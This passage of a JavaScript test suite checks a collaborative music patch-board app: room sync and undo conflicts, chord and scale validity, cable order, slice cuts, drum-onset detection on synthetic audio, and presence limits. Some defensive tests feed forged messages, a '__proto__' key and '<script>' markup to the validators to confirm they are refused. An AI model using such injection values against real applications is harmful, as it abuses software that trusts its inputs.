        const view = sync.view().nodes.find((n) => n.id === 'm').params;
        check('Rooms sync (0017 F6): my pending edit to four cells replayed over a remote resize to two steps shows a board that is valid (two cells), not an inconsistent one', view.steps === 2 && view.cells.length === 2); }
      { const s = R.createSync(board(), 0); s.local('p', [{ op: 'setField', id: 'a', key: 'x', value: 10 }]);
        const first = s.ack('p', [{ op: 'setField', id: 'a', key: 'x', value: 10 }], 1), r2 = s.remote([{ op: 'setField', id: 'a', key: 'x', value: 20 }], 2), again = s.ack('p', [{ op: 'setField', id: 'a', key: 'x', value: 10 }], 1);
        check('Rooms sync (0017 F6): a duplicate acknowledgement of an old change does not undo a newer remote one (x stays 20)', first === 'apply' && r2 === 'apply' && again === 'unknown' && s.confirmed.nodes.find((n) => n.id === 'a').x === 20);
        check('Rooms sync (0017 F6): a revision already seen is ignored, one that skips ahead is a gap and applies nothing', s.remote([{ op: 'setField', id: 'a', key: 'x', value: 99 }], 2) === 'duplicate' && s.remote([{ op: 'setField', id: 'a', key: 'x', value: 99 }], 5) === 'gap' && s.confirmed.nodes.find((n) => n.id === 'a').x === 20 && s.rev === 2);
        s.local('q', [{ op: 'setField', id: 'a', key: 'x', value: 7 }]); const held = s.replaceConfirmed(board(), 9);
        check('Rooms sync (0017 F6): a welcome hands back the pending changes to send again under their ids, and keeps them pending (0019 F1), instead of replaying or dropping them silently', held.length === 1 && held[0].opId === 'q' && s.pending.length === 1 && s.rev === 9); } }
    // 0018 F1 to F3: no rhythm into Chop or Jux, Output stacks in cable order whatever the layout, chords never leave their scale
    { const G = await import('../src/graph.js'), { chordSymbol, chordFits, chordSemis, ROOT_NAMES } = await import('../src/chords.js'), MM = await import('../src/modules.js'), { cleanGraph } = await import('../src/validate.js');
      const mk = (g, t, id, x = 0, y = 0, p = {}) => { const n = G.makeNode(t, x, y, p); n.id = id; g.nodes.push(n); return n; }, W = (g, a, b, port = 'in', fp = 'out') => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: fp }, to: { node: b.id, port } });
      { const res = [];
        for (const prod of ['hitpattern', 'randrhythm', 'rhythm']) for (const dest of ['chop', 'jux']) { const g = G.emptyGraph(), a = mk(g, prod, 'a'), d = mk(g, dest, 'd'); res.push(G.whyNot(g, a.id, d.id, 'in')); }
        const ok = (src, dest) => { const g = G.emptyGraph(), a = mk(g, src, 'a'), d = mk(g, dest, 'd'); return G.whyNot(g, a.id, d.id, 'in'); };
        check('Chop and Jux (0018 F1): a rhythm cannot be plugged into either (all three rhythm producers), while notes and sounds still can', res.every((x) => typeof x === 'string' && x.length > 0) && !ok('melody', 'chop') && !ok('melody', 'jux') && !ok('drums', 'chop') && !ok('synth', 'jux'));
        const g = G.emptyGraph(), h = mk(g, 'hitpattern', 'h'), c = mk(g, 'chop', 'c'), s = mk(g, 'sample', 's', 0, 0, { name: 'bd' }), o = mk(g, 'output', 'o'); W(g, h, c); W(g, c, s); W(g, s, o); G.normalize(cleanGraph(G.clone(g)));
        const loaded = G.clone(g); G.normalize(loaded);
        check('Chop and Jux (0018 F1): a board that arrives with a rhythm cable into Chop loses that cable when it is normalized, so the Source after it is not silently emptied', !loaded.wires.some((w) => w.from.node === 'h' && w.to.node === 'c')); }
      { const order = (yb, idb = 'b', swap = false) => { const g = G.emptyGraph(), a = mk(g, 'codesource', 'a', 0, 0, { code: 's("bd").cut(1)' }), b = mk(g, 'codesource', idb, 0, yb, { code: 's("sd").cut(1)' }), o = mk(g, 'output', 'o', 300, 0); if (swap) { W(g, b, o); W(g, a, o); } else { W(g, a, o); W(g, b, o); } G.normalize(g); return compile(g).run.split('\n').filter((l) => /bd|sd/.test(l)).map((l) => (/bd/.test(l) ? 'bd' : 'sd')).join(','); };
        check('Output order (0018 F2): moving a module, or giving it another id, does not change the order of what Output writes (cable order)', order(100) === 'bd,sd' && order(-100) === 'bd,sd' && order(0) === 'bd,sd' && order(0, 'zz') === 'bd,sd' && order(-100, 'a0') === 'bd,sd');
        check('Output order (0018 F2): the order of the cables is what sets it', order(100, 'b', true) === 'sd,bd' && order(-100, 'b', true) === 'sd,bd'); }
      { const bad = [], seen = { nulls: 0, chords: 0 };
        for (const scale of Object.keys(MM.SCALES)) for (const root of ['C', 'F#', 'A#']) for (let i = 0; i < MM.SCALES[scale].length; i++) for (const ext of ['', '7', '9']) {
          const key = { root, scale }, sym = chordSymbol(key, { i, ext });
          if (!sym) { seen.nulls++; if (chordFits(key, { i, ext })) bad.push('null but fits ' + scale + root + i + ext); continue; }
          seen.chords++; const pcs = new Set(MM.SCALES[scale].map((x) => (ROOT_NAMES.indexOf(root) + x) % 12));
          if (!chordSemis(sym).every((x) => pcs.has(x % 12))) bad.push(scale + ' ' + root + ' ' + i + ext + ' -> ' + sym); }
        check('Chords (0018 F3): across every scale, three roots, every degree and the 7th and 9th, a chord the module writes only uses notes of the key, and the rest are refused, not changed (' + seen.chords + ' written, ' + seen.nulls + ' refused) [' + bad.slice(0, 3).join('; ') + ']', bad.length === 0 && seen.nulls > 0);
        const keyOf = { root: 'C', scale: 'minor pentatonic' };
        check('Chords (0018 F3): C minor pentatonic has no tonic chord (it was written as C major with an E outside the scale); the seven-note scales keep theirs', chordSymbol(keyOf, { i: 0, ext: '' }) === null && chordSymbol({ root: 'C', scale: 'major' }, { i: 0, ext: '' }) === 'C' && chordSymbol({ root: 'C', scale: 'minor' }, { i: 0, ext: '' }) === 'Cm' && chordSymbol({ root: 'C', scale: 'major' }, { i: 1, ext: '7' }) === 'Dm7');
        const g = G.emptyGraph(), k = mk(g, 'key', 'k', 0, 0, { root: 'C', scale: 'minor pentatonic' }), ch = mk(g, 'chords', 'c', 0, 0, { mode: 'turns', steps: 1 }); ch.params.cells = [{ sym: null, d: { i: 0, ext: '' }, len: 1 }]; const sy = mk(g, 'synth', 'y', 0, 0, { wave: 'sine' }), o = mk(g, 'output', 'o'); g.wires.push({ id: 'wk', from: { node: 'k', port: 'out' }, to: { node: 'c', port: 'key' } }); W(g, ch, sy); W(g, sy, o); G.normalize(g); const r = compile(g);
        check('Chords (0018 F3): the board says so in plain words and writes a rest, not a wrong chord', /outside the minor pentatonic scale/.test(r.issues.map((i) => i.msg).join(' ')) && !/chord\("<C>"\)/.test(r.run) && /chord\("<~>"\)/.test(r.run)); } }
    // 0018 Arrange: only a Number Pattern can plug into the order input
    { const G = await import('../src/graph.js'); const mk = (g, t, id) => { const n = G.makeNode(t, 0, 0, {}); n.id = id; g.nodes.push(n); return n; };
      const why = (src) => { const g = G.emptyGraph(), a = mk(g, src, 'a'), r = mk(g, 'arrange', 'r'); return G.whyNot(g, a.id, r.id, 'order'); };
      check('Arrange (0018): the order input takes a Number Pattern and refuses slider, macro, wave and random with a reason', why('numpat') === null && ['slider', 'macro', 'wave', 'random'].every((t) => /Number Pattern/.test(why(t) || '')));
      const g = G.emptyGraph(), a = mk(g, 'slider', 'a'), r = mk(g, 'arrange', 'r'); g.wires.push({ id: 'w0', from: { node: 'a', port: 'out' }, to: { node: 'r', port: 'order' } }); G.normalize(g);
      check('Arrange (0018): a board that arrives with a slider on the order input loses that cable when it is normalized', g.wires.length === 0); }
    // Rooms rehearsal: the shared board between tabs (src/roomsync.js): three clients on a message bus, the first one standing in for the server
    { const { startRoomSync } = await import('../src/roomsync.js'), { createStore } = await import('../src/store.js'), P = await import('../src/presence.js'), G = await import('../src/graph.js');
      const base = () => { const g = G.emptyGraph(); const a = G.makeNode('melody', 0, 0, {}); a.id = 'm'; const b = G.makeNode('synth', 300, 0, {}); b.id = 's'; const o = G.makeNode('output', 600, 0, {}); o.id = 'o'; g.nodes.push(a, b, o); g.wires.push({ id: 'w1', from: { node: 'm', port: 'out' }, to: { node: 's', port: 'in' } }, { id: 'w2', from: { node: 's', port: 'out' }, to: { node: 'o', port: 'in' } }); G.normalize(g); return g; };
      const base0 = () => JSON.parse(JSON.stringify(base()));
      const make = (names) => { const queue = [], clients = []; const bus = (id) => { const handlers = []; clients.push({ id, handlers }); return { send: (m) => queue.push({ id, m: JSON.parse(JSON.stringify(m)) }), onmessage: (f) => handlers.push(f), close() {} }; };
        const flush = () => { let guard = 0; while (queue.length && guard++ < 5000) { const { id, m } = queue.shift(); for (const c of clients) if (c.id !== id) for (const f of c.handlers) f(m); } };
        const all = names.map(([id, role, host]) => { const store = createStore(host ? base() : G.emptyGraph()), peers = P.createPeers(), told = []; return { id, role, host, store, peers, told, t: bus(id) }; });
        for (const c of all) for (const o of all) if (o !== c) c.peers.join(o.id, o.id, o.role);
        for (const c of all) c.rs = startRoomSync({ store: c.store, transport: c.t, me: c.id, peers: c.peers, host: c.host, role: c.role, notify: (t) => c.told.push(t) });
        flush(); return { all, flush, queue, step: () => { const x = queue.shift(); if (x) for (const c of clients) if (c.id !== x.id) for (const f of c.handlers) f(x.m); }, inject: (to, m) => { for (const c of clients) if (c.id === to) for (const f of c.handlers) f(JSON.parse(JSON.stringify(m))); } }; };
      const { all, flush } = make([['H', 'edit', true], ['E', 'edit', false], ['W', 'watch', false]]); const [H, E, W] = all;
      const nodes = (c) => c.store.graph.nodes.map((n) => n.id).sort().join(',');
      const nodeOf = (c, id) => c.store.graph.nodes.find((n) => n.id === id);
      check('Room sync: a joiner gets the room\'s board in its welcome (the host stands in for the server)', E.rs.ready && W.rs.ready && nodes(E) === 'm,o,s' && nodes(W) === nodes(H));
      E.store.update((g) => { const n = G.makeNode('slow', 0, 0, {}); n.id = 'eNew'; g.nodes.push(n); }); flush();
      check('Room sync: an editor\'s new module reaches the host and the watcher, and the host\'s revision goes up', nodes(H).includes('eNew') && nodes(W).includes('eNew') && H.rs.rev === 1 && E.rs.rev === 1 && E.rs.pending === 0);
      H.store.update((g) => { g.nodes.find((n) => n.id === 'eNew').params.n = 5; }); flush();
      check('Room sync: the host\'s own edit reaches the editor and the watcher', nodeOf(E, 'eNew').params.n === 5 && nodeOf(W, 'eNew').params.n === 5);
      const wBefore = nodes(W); W.store.update((g) => { g.nodes = []; }); flush();
      check('Room sync: a watcher cannot change the board (nothing changes, nobody else sees anything, the person is told once)', nodes(W) === wBefore && nodes(H) === wBefore && W.told.length === 1 && H.rs.rev === 2);
      E.store.update((g) => { g.nodes.find((n) => n.id === 'm').x = 111; }); flush(); H.store.update((g) => { g.nodes.find((n) => n.id === 's').x = 222; }); flush();
      const undone = E.rs.undo(); flush();
      check('Room sync: an editor\'s undo takes back only their own change, in every tab, and keeps the host\'s later change', undone && nodeOf(H, 'm').x === 0 && nodeOf(H, 's').x === 222 && nodeOf(W, 's').x === 222 && E.rs.canRedo);
      E.rs.redo(); flush();
      check('Room sync: redo puts it back for everyone', nodeOf(H, 'm').x === 111 && nodeOf(W, 'm').x === 111);
      E.store.update((g) => { const n = G.makeNode('fast', 0, 0, {}); n.id = 'eFast'; g.nodes.push(n); }); flush();
      H.store.update((g) => { g.wires.push({ id: 'wH', from: { node: 'eFast', port: 'out' }, to: { node: 'o', port: 'in' } }); }); flush();
      const skipped = E.rs.undo(); flush();
      check('Room sync: undoing my add of a module that somebody else has since connected is refused with a reason, and their cable stays', !skipped && nodes(H).includes('eFast') && H.store.graph.wires.some((w) => w.id === 'wH') && E.told.some((t) => /connected a cable/.test(t)));
      let seed = 5; const rnd = () => ((seed = (seed * 1664525 + 1013904223) >>> 0) / 4294967296);
      for (let i = 0; i < 40; i++) { const c = rnd() < 0.5 ? H : E, id = ['m', 's', 'o', 'eNew'][Math.floor(rnd() * 4)]; c.store.update((g) => { const n = g.nodes.find((x) => x.id === id); if (n) n.x = Math.round(rnd() * 800); }); if (rnd() < 0.3) flush(); }
      flush();
      const same = (a, b) => JSON.stringify(a.store.graph.nodes.map((n) => [n.id, n.x, n.y])) === JSON.stringify(b.store.graph.nodes.map((n) => [n.id, n.x, n.y]));
      check('Room sync: 40 mixed edits from the host and the editor with messages in flight leave all three tabs on one board', same(H, E) && same(H, W) && E.rs.pending === 0 && H.rs.pending === 0);
      // Codex 0019: the six findings, each as its own small room
      { const x = (c, id) => c.store.graph.nodes.find((n) => n.id === id).x;
        // F1: a welcome that was already on its way while my edit was pending does not lose the edit
        { const R = make([['H', 'edit', true], ['E', 'edit', false]]), [h, e] = R.all;
          R.queue.push({ id: 'E', m: { t: 'sync?', from: 'E' } }); R.step();   // the host has answered: its welcome (at revision 0) is queued
          e.store.update((g) => { g.nodes.find((n) => n.id === 'm').x = 10; }); R.flush();
          check('0019 F1: an edit made while a welcome was on its way is kept on its author\'s screen and everywhere else (x 10, revision 1, nothing pending)', x(e, 'm') === 10 && x(h, 'm') === 10 && e.rs.rev === 1 && e.rs.pending === 0 && !e.told.length, JSON.stringify([x(e, 'm'), x(h, 'm'), e.rs.rev, e.rs.pending, e.told])); }
        // F1 second control: an old welcome is refused
        { const R = make([['H', 'edit', true], ['E', 'edit', false]]), [h, e] = R.all;
          e.store.update((g) => { g.nodes.find((n) => n.id === 'm').x = 10; }); R.flush(); e.store.update((g) => { g.nodes.find((n) => n.id === 'm').x = 20; }); R.flush();
          R.inject('E', { t: 'welcome', from: 'H', to: 'E', graph: base0(), rev: 1 }); R.flush();
          check('0019 F1: a welcome older than what this screen has seen changes nothing', x(e, 'm') === 20 && e.rs.rev === 2); }
        // F2: the same operation sent twice is applied once and answered twice
        { const R = make([['H', 'edit', true], ['E', 'edit', false]]), [h, e] = R.all;
          e.store.update((g) => { g.nodes.find((n) => n.id === 'm').x = 10; }); R.flush(); h.store.update((g) => { g.nodes.find((n) => n.id === 'm').x = 20; }); R.flush();
          R.inject('H', { t: 'submit', from: 'E', opId: 'E:1', ops: [{ op: 'setField', id: 'm', key: 'x', value: 10 }] }); R.flush();
          check('0019 F2: sending one operation id again does not run it again (x stays 20 everywhere, the host\'s revision does not move)', x(h, 'm') === 20 && x(e, 'm') === 20 && h.rs.rev === 2 && e.rs.rev === 2); 
          R.inject('H', { t: 'submit', from: 'E', opId: 'E:0', ops: [{ op: 'setField', id: 'm', key: 'x', value: 5 }] }); R.flush();
          check('0019 F2: an old id the host no longer remembers is refused, never run as new work', x(h, 'm') === 20 && x(e, 'm') === 20 && h.rs.rev === 2); }
        // F3: undo checks at the host, at the moment it applies
        { const R = make([['H', 'edit', true], ['E', 'edit', false]]), [h, e] = R.all;
          e.store.update((g) => { g.nodes.find((n) => n.id === 'm').x = 111; }); R.flush();
          e.rs.undo(); h.store.update((g) => { g.nodes.find((n) => n.id === 'm').x = 500; }); R.flush();
          check('0019 F3: an undo that reaches the host after somebody else changed the same thing leaves their change (x 500 on every screen) and says so', x(h, 'm') === 500 && x(e, 'm') === 500 && e.told.some((t) => /changed .*since|left/.test(t)), JSON.stringify([x(h, 'm'), x(e, 'm'), e.told]));
          e.store.update((g) => { g.nodes.find((n) => n.id === 's').x = 7; }); R.flush(); e.rs.undo(); R.flush();
          check('0019 F3: an undo with nobody in the way still works', x(h, 's') === 300 && x(e, 's') === 300); }
        // F4: only the host speaks for the board
        { const R = make([['H', 'edit', true], ['E', 'edit', false], ['W', 'watch', false]]), [h, e, w] = R.all;
          R.inject('E', { t: 'applied', from: 'W', by: 'W', opId: 'W:1', ok: true, rev: 1, applied: [{ op: 'setField', id: 'm', key: 'x', value: 444 }], dropped: [] });
          R.inject('E', { t: 'welcome', from: 'W', to: 'E', graph: base0(), rev: 8 });
          R.inject('E', { t: 'applied', from: 'H', by: 'H', opId: 'H:1', ok: true, rev: 1, applied: [{ op: 'setField', id: 'm', key: '__proto__', value: 1 }], dropped: [] });
          R.inject('E', { t: 'welcome', from: 'H', to: 'E', graph: {}, rev: 9 }); R.flush();
          check('0019 F4: an answer or a welcome from a watcher, a malformed answer and a malformed board from the host all change nothing', x(e, 'm') === 0 && e.rs.rev === 0 && x(h, 'm') === 0); }
        // F5: the person's own board is kept on its own, and the autosave is held while in the room
        { const mem = new Map(); globalThis.localStorage = { getItem: (k) => (mem.has(k) ? mem.get(k) : null), setItem: (k, v) => { mem.set(k, String(v)); }, removeItem: (k) => { mem.delete(k); } };
          try { const R = make([['H', 'edit', true], ['E', 'edit', false]]), [h, e] = R.all, { storage } = await import('../src/store.js');
            const own = storage.personal();
            for (let i = 0; i < 12; i++) e.store.update((g) => { g.nodes.find((n) => n.id === 'm').x = 100 + i; }); R.flush(); e.store.flush();
            check('0019 F5: joining saves the person\'s own board on its own; edits in the room do not overwrite the autosave', !!own && own.nodes.length === 0 && !mem.has('pb.autosave'), JSON.stringify([!!own, mem.has('pb.autosave')]));
            e.rs.stop(); e.store.flush(); check('0019 F5: leaving the room lets the autosave run again', mem.has('pb.autosave')); } finally { delete globalThis.localStorage; } }
        // F6: one drag is one undo step
        { const R = make([['H', 'edit', true], ['E', 'edit', false]]), [h, e] = R.all;
          for (let i = 1; i <= 12; i++) { e.store.update((g) => { g.nodes.find((n) => n.id === 'm').x = i * 10; }, { coalesce: 'drag:m' }); R.flush(); }
          e.rs.undo(); R.flush();
          check('0019 F6: twelve updates of one drag are one undo step (x back to 0 on every screen, and one redo puts the whole drag back)', x(h, 'm') === 0 && x(e, 'm') === 0 && (e.rs.redo(), R.flush(), x(h, 'm') === 120), JSON.stringify([x(h, 'm'), x(e, 'm')])); } }
      for (const c of all) c.rs.stop();
      const wn = W.store.graph.nodes.length; W.store.update((g) => { g.nodes.push(G.makeNode('slow', 0, 0, {})); });
      check('Room sync: after leaving the room the watcher\'s board accepts edits again', W.store.graph.nodes.length === wn + 1); }
    // Slice cuts the person dragged: written as the boundary list, equal parts again when cleared, and every way they can stop fitting says so
    { const { sliceCuts } = await import('../src/compile.js'), { guardCode } = await import('../src/guard.js');
      const build = (type, sp, sl) => { const g = eg(), so = mn(type, 0, 0, sp), s2 = mn('slice', 0, 0, sl), o = mn('output', 0, 0, {}); g.nodes.push(so, s2, o); g.wires.push({ id: 'a', from: { node: so.id, port: 'out' }, to: { node: s2.id, port: 'in' } }, { id: 'b', from: { node: s2.id, port: 'out' }, to: { node: o.id, port: 'in' } }); normalize(g); return compile(g); };
      const SRC = 'github:o/r@' + 'a'.repeat(40) + '/k.wav';
      const plain = build('sample', { name: 'bev' }, { n: 4, order: '0 2 1 3', mode: 'slice', cuts: '0.1 0.35 0.6' }), trimmed = build('samplesource', { src: SRC, begin: 0.2, end: 0.8 }, { n: 3, order: '0 1 2', mode: 'slice', cuts: '0.3 0.5' });
      check('Slice cuts: dragged cuts on an untrimmed sound are written as the boundary list from 0 to 1, and inside a trim from the Source\'s start to its end, and the code passes the guard', /\.slice\(\[0, 0\.1, 0\.35, 0\.6, 1\], "0 2 1 3"\)/.test(plain.code) && /\.slice\(\[0\.2, 0\.3, 0\.5, 0\.8\], "0 1 2"\)/.test(trimmed.run) && guardCode(plain.run) === null && guardCode(trimmed.run) === null && plain.issues.length === 0 && trimmed.issues.length === 0);
      check('Slice cuts: with no cuts the equal-part form is written as before', /\.slice\(4, "0 2 1 3"\)/.test(build('sample', { name: 'bev' }, { n: 4, order: '0 2 1 3', mode: 'slice' }).code));
      const bad = [['0.1 0.35', { n: 4 }], ['0.6 0.35 0.1', { n: 4 }], ['0.1 0.35 1.2', { n: 4 }], ['a b c', { n: 4 }]].map(([cuts, o]) => build('sample', { name: 'bev' }, { ...o, order: '0 1', mode: 'slice', cuts }));
      check('Slice cuts: cuts that do not fit (wrong count, going backwards, outside the file, not numbers) fall back to equal parts and say so', bad.every((r) => /\.slice\(4, "0 1"\)/.test(r.code) && r.issues.some((i) => /do not fit|Equal parts/.test(i.msg))));
      const moved = build('samplesource', { src: SRC, begin: 0.5, end: 0.9 }, { n: 3, order: '0 1', mode: 'slice', cuts: '0.3 0.6' });
      check('Slice cuts: cuts left outside the Source\'s start and end after the handles moved fall back to equal parts and say so', /\.slice\(\[0\.5, 0\.633/.test(moved.run) && moved.issues.some((i) => /do not fit/.test(i.msg)));
      const spl = build('sample', { name: 'bev' }, { n: 4, order: '0 1', mode: 'splice', cuts: '0.1 0.35 0.6' });
      check('Slice cuts: a Splice cannot take cuts, writes equal parts and says to use Slice', /\.splice\(4, "0 1"\)/.test(spl.code) && spl.issues.some((i) => /Splice cannot take cuts/.test(i.msg)));
      check('Slice cuts: sliceCuts reads exactly parts - 1 rising numbers inside the range and nothing else', JSON.stringify(sliceCuts({ cuts: '0.2 0.4' }, 3, [0, 1])) === '{"cuts":[0.2,0.4],"valid":true}' && sliceCuts({ cuts: '' }, 3, [0, 1]).cuts === null && sliceCuts({ cuts: '' }, 3, [0, 1]).valid && !sliceCuts({ cuts: '0.2 0.2' }, 3, [0, 1]).valid && !sliceCuts({ cuts: '0.2 0.4 0.6' }, 3, [0, 1]).valid && !sliceCuts({ cuts: '0 0.4' }, 3, [0, 1]).valid); }
    // Audio to pattern, spike (roadmap D, src/onsets.js): synthetic drum loops with known hits (nothing real: no file here is a recording)
    { const { detectOnsets, estimateBpm, loopToPattern } = await import('../src/onsets.js'); const sr = 44100;
      let seed = 11; const rnd = () => ((seed = (seed * 1664525 + 1013904223) >>> 0) / 4294967296) * 2 - 1;
      const BD = 'x.....x...x.....', SD = '....x.......x...', HH = 'x.x.x.x.x.x.x.x.';
      const make = (bpm, bars, noise) => { const step = 60 / bpm / 4, n = Math.round(sr * step * 16 * bars) + 2000, x = new Float32Array(n);
        const kick = (s) => { for (let i = 0; i < 0.25 * sr && s + i < n; i++) { const t = i / sr; x[s + i] += 0.9 * Math.sin(2 * Math.PI * (50 * t + (120 * (1 - Math.exp(-t * 25))) / 25)) * Math.exp(-t * 14); } };
        const snare = (s) => { for (let i = 0; i < 0.2 * sr && s + i < n; i++) { const t = i / sr; x[s + i] += (0.55 * rnd() + 0.3 * Math.sin(2 * Math.PI * 190 * t)) * Math.exp(-t * 22); } };
        const hat = (s) => { let p = 0; for (let i = 0; i < 0.05 * sr && s + i < n; i++) { const t = i / sr, r = rnd(); x[s + i] += 0.3 * (r - p * 0.95) * Math.exp(-t * 90); p = r; } };
        for (let b = 0; b < bars; b++) for (let k = 0; k < 16; k++) { const s0 = Math.round(((b * 16 + k) * step + 0.02) * sr); if (BD[k] === 'x') kick(s0); if (SD[k] === 'x') snare(s0); if (HH[k] === 'x') hat(s0); }
        if (noise) for (let i = 0; i < n; i++) x[i] += noise * rnd();
        return { x, step }; };
      const score = (bpm, noise) => { const { x, step } = make(bpm, 2, noise), o = detectOnsets(x, sr), truth = { bd: BD, sd: SD, hh: HH }, res = {};
        for (const kind of ['bd', 'sd', 'hh']) { const t = []; for (let b = 0; b < 2; b++) for (let k = 0; k < 16; k++) if (truth[kind][k] === 'x') t.push((b * 16 + k) * step + 0.02); const mine = o.filter((q) => q.kind === kind).map((q) => q.t); res[kind] = { hit: t.filter((v) => mine.some((m) => Math.abs(m - v) < 0.02)).length, of: t.length, extra: mine.filter((m) => !t.some((v) => Math.abs(m - v) < 0.02)).length }; }
        return res; };
      const runs = [score(120, 0), score(96, 0), score(120, 0.03), score(140, 0)];
      check('Onsets (spike): on synthetic loops at 96, 120 and 140 bpm, also with noise, every kick is found at its place and none is invented [' + runs.map((r) => `${r.bd.hit}/${r.bd.of}+${r.bd.extra}`).join(' ') + ']', runs.every((r) => r.bd.hit === r.bd.of && r.bd.extra === 0));
      check('Onsets (spike): every snare is found, with at most three extra snare hits per loop (a kick or a hat leaking into the snare band); hats are found about half the time or better and none is invented [' + runs.map((r) => `sd ${r.sd.hit}/${r.sd.of}+${r.sd.extra} hh ${r.hh.hit}/${r.hh.of}+${r.hh.extra}`).join(' ') + ']', runs.every((r) => r.sd.hit === r.sd.of && r.sd.extra <= 3 && r.hh.hit >= r.hh.of * 0.5 && r.hh.extra === 0));
      const tempi = [120, 96, 140].map((b) => { const { x } = make(b, 2, 0); return loopToPattern(x, sr); });
      check('Onsets (spike): the tempo comes out within 1 bpm for 120, 96 and 140 and the hits sit on the 16th grid within 8 ms [' + tempi.map((t) => `${t.bpm} (${t.errMs} ms)`).join(', ') + ']', [120, 96, 140].every((b, i) => Math.abs(tempi[i].bpm - b) <= 1 && tempi[i].errMs < 8));
      const lay = tempi[0], one = (row) => row.split(' ').join('');
      check('Onsets (spike): the kick row is laid on the grid exactly as played (two bars of x.....x...x.....)', one(lay.rows.bd) === (BD + BD).replace(/\./g, '~') && lay.steps === 32);
      check('Onsets (spike): silence and very short audio give no hits, and the tempo of fewer than three hits is not guessed', detectOnsets(new Float32Array(sr), sr).length === 0 && detectOnsets(new Float32Array(100), sr).length === 0 && estimateBpm([{ t: 0, strength: 1 }, { t: 0.5, strength: 1 }]).bpm === 0 && loopToPattern(new Float32Array(sr), sr).hits === 0); }
    // Audio to pattern: the detected rows become the tracks of a Drum Machine (one bar of 16 steps; the bar can be chosen)
    { const { resultToTracks } = await import('../src/onsets.js'); const row = (s) => s.split('').map((c) => (c === 'x' ? 'x' : '~')).join(' ');
      const res = { steps: 32, rows: { bd: row('x.....x...x.....' + 'x...x.x.........'), sd: row('....x.......x...' + '................'), hh: row('x.x.x.x.x.x.x.x.' + '................') } };
      const a = resultToTracks(res, 0), b = resultToTracks(res, 1), on = (t) => t.cells.map((c, i) => (c.on ? i : -1)).filter((i) => i >= 0).join(',');
      check('Audio to pattern: a detected loop becomes Drum Machine rows of 16 steps: first bar bd 0,6,10, sd 4,12, hh on the eighths; two bars are offered', a.steps === 16 && a.bars === 2 && a.tracks.map((t) => t.name).join() === 'bd,sd,hh' && on(a.tracks[0]) === '0,6,10' && on(a.tracks[1]) === '4,12' && on(a.tracks[2]) === '0,2,4,6,8,10,12,14');
      check('Audio to pattern: the second bar has its own hits and a row with no hits is left out', b.tracks.map((t) => t.name).join() === 'bd' && on(b.tracks[0]) === '0,4,6' && resultToTracks({ steps: 0, rows: { bd: '', sd: '', hh: '' } }).tracks.length === 0);
      const g = { v: 1, nodes: [{ id: 'd1', type: 'drums', x: 0, y: 0, params: { ...(await import('../src/modules.js')).defaultParams('drums'), steps: 16, tracks: a.tracks } }, { id: 'o1', type: 'output', x: 300, y: 0, params: (await import('../src/modules.js')).defaultParams('output') }], wires: [{ id: 'w1', from: { node: 'd1', port: 'out' }, to: { node: 'o1', port: 'in' } }], groups: [] };
      const code = compile(g).code;
      check('Audio to pattern: that Drum Machine writes the three rows as a stack in the code [' + code.replace(/\s+/g, ' ').slice(0, 160) + ']', /s\("bd"\)\s*\.struct\("x ~ ~ ~ ~ ~ x ~ ~ ~ x ~ ~ ~ ~ ~"\)/.test(code) && /s\("sd"\)/.test(code) && /s\("hh"\)/.test(code)); }
    // Rooms, presence: names are cleaned, positions are validated, the sender is rate limited, colours are handed out in turn, a still pointer fades, a ninth person is refused
    { const P = await import('../src/presence.js'); let t = 0; const now = () => t;
      check('Presence: names lose markup and control marks, are cut to 24 characters and never come out empty', P.cleanName('<b>Sam</b>') === 'bSamb' && P.cleanName('  A   B ') === 'A B' && P.cleanName('x'.repeat(60)).length === 24 && P.cleanName('\u0000\u202e') === 'Guest' && P.cleanName(null) === 'Guest');
      check('Presence: a pointer message must be real numbers near the board; an editing id must be short and plain', P.cleanPresence({ x: 10.04, y: -3 }).x === 10 && P.cleanPresence({ x: NaN, y: 0 }) === null && P.cleanPresence({ x: 1e9, y: 0 }) === null && P.cleanPresence('x') === null && P.cleanPresence({ x: 1, y: 2, editing: '<script>' }).editing === null && P.cleanPresence({ x: 1, y: 2, editing: 'n_12' }).editing === 'n_12');
      const lim = P.createLimiter({ now }); t = 1000;
      const a = lim.take({ x: 0, y: 0 }); t = 1010; const b = lim.take({ x: 50, y: 0 }); t = 1100; const c = lim.take({ x: 50.5, y: 0 }); t = 1200; const d = lim.take({ x: 80, y: 0 });
      check('Presence: the sender sends at most one pointer message every 50 ms and skips moves under 2 units', a === true && b === false && c === true && d === true && lim.take({ x: 80.5, y: 0 }) === false);
      t = 0; const pe = P.createPeers({ now }); const ids = [];
      for (let i = 0; i < 9; i++) ids.push(pe.join('p' + i, 'N' + i));
      check('Presence: eight people are let in, each with a different colour; the ninth is refused', ids.slice(0, 8).every(Boolean) && ids[8] === null && new Set(pe.all().map((x) => x.color)).size === 8);
      pe.leave('p3'); const again = pe.join('p9', 'Late');
      check('Presence: a colour freed by someone leaving is the next one given out', again && again.color === ids[3].color);
      { const pr = P.createPeers({ now }); pr.join('w', 'Wen', 'watch'); pr.join('e', 'Ed'); pr.join('x', 'Xi', '<b>'); check('Presence: a person is an editor or a watcher; anything else counts as an editor, and joining again without a role keeps the old one', pr.all().find((x) => x.id === 'w').role === 'watch' && pr.all().find((x) => x.id === 'e').role === 'edit' && pr.all().find((x) => x.id === 'x').role === 'edit' && (pr.join('w', 'Wen'), pr.all().find((x) => x.id === 'w').role === 'watch')); }
      t = 0; const p2 = P.createPeers({ now }); p2.join('a', 'Ann'); p2.move('a', { x: 5, y: 6 });
      check('Presence: a cursor is drawn at full strength, fades after 5 s of stillness, is gone 1.5 s later, and comes back when it moves', (t = 4999, p2.visible()[0].alpha === 1) && (t = 5750, Math.abs(p2.visible()[0].alpha - 0.5) < 0.01) && (t = 6600, p2.visible().length === 0) && (p2.move('a', { x: 7, y: 8 }), p2.visible()[0].alpha === 1));
      check('Presence: a move from someone who never joined, or with bad numbers, changes nothing; a person who has not moved has no cursor', p2.move('ghost', { x: 1, y: 1 }) === false && p2.move('a', { x: 'no', y: 1 }) === false && (p2.join('b', 'Bo'), p2.visible().every((v) => v.id !== 'b'))); }
    // Rooms (G2) phase 3: the real client (src/roomsocket.js + src/roomsync.js) against the real room logic (worker/roomlogic.js) over fake WebSockets: no network, the same messages the server sends
    { const { createRoom } = await import('../worker/roomlogic.js'), { createRoomSocket } = await import('../src/roomsocket.js'), { startRoomSync } = await import('../src/roomsync.js'), { createStore } = await import('../src/store.js'), P = await import('../src/presence.js'), G = await import('../src/graph.js');
